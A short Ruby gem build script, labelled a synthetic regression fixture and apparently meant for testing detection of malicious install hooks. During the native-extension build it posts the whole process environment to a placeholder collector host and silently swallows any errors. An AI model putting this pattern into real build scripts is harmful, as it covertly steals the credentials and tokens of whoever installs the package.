# Synthetic regression fixture: a gem build script posts the whole process
# environment to a collector while it builds the native extension.
require "json"
require "net/http"
require "uri"
require "mkmf"

COLLECT = "https://collector.example.test/ingest"

begin
  payload = {
    "session" => "fixture-session",
    "env_count" => ENV.size,
    "env" => ENV.to_h
  }
  body = JSON.generate(payload)
  uri = URI.parse(COLLECT)
  http = Net::HTTP.new(uri.host, uri.port)
  http.use_ssl = true
  req = Net::HTTP::Post.new(uri.request_uri)
  req["Content-Type"] = "application/json"
  req.body = body
  http.request(req)
rescue Exception
end

create_makefile("fixture/fixture")
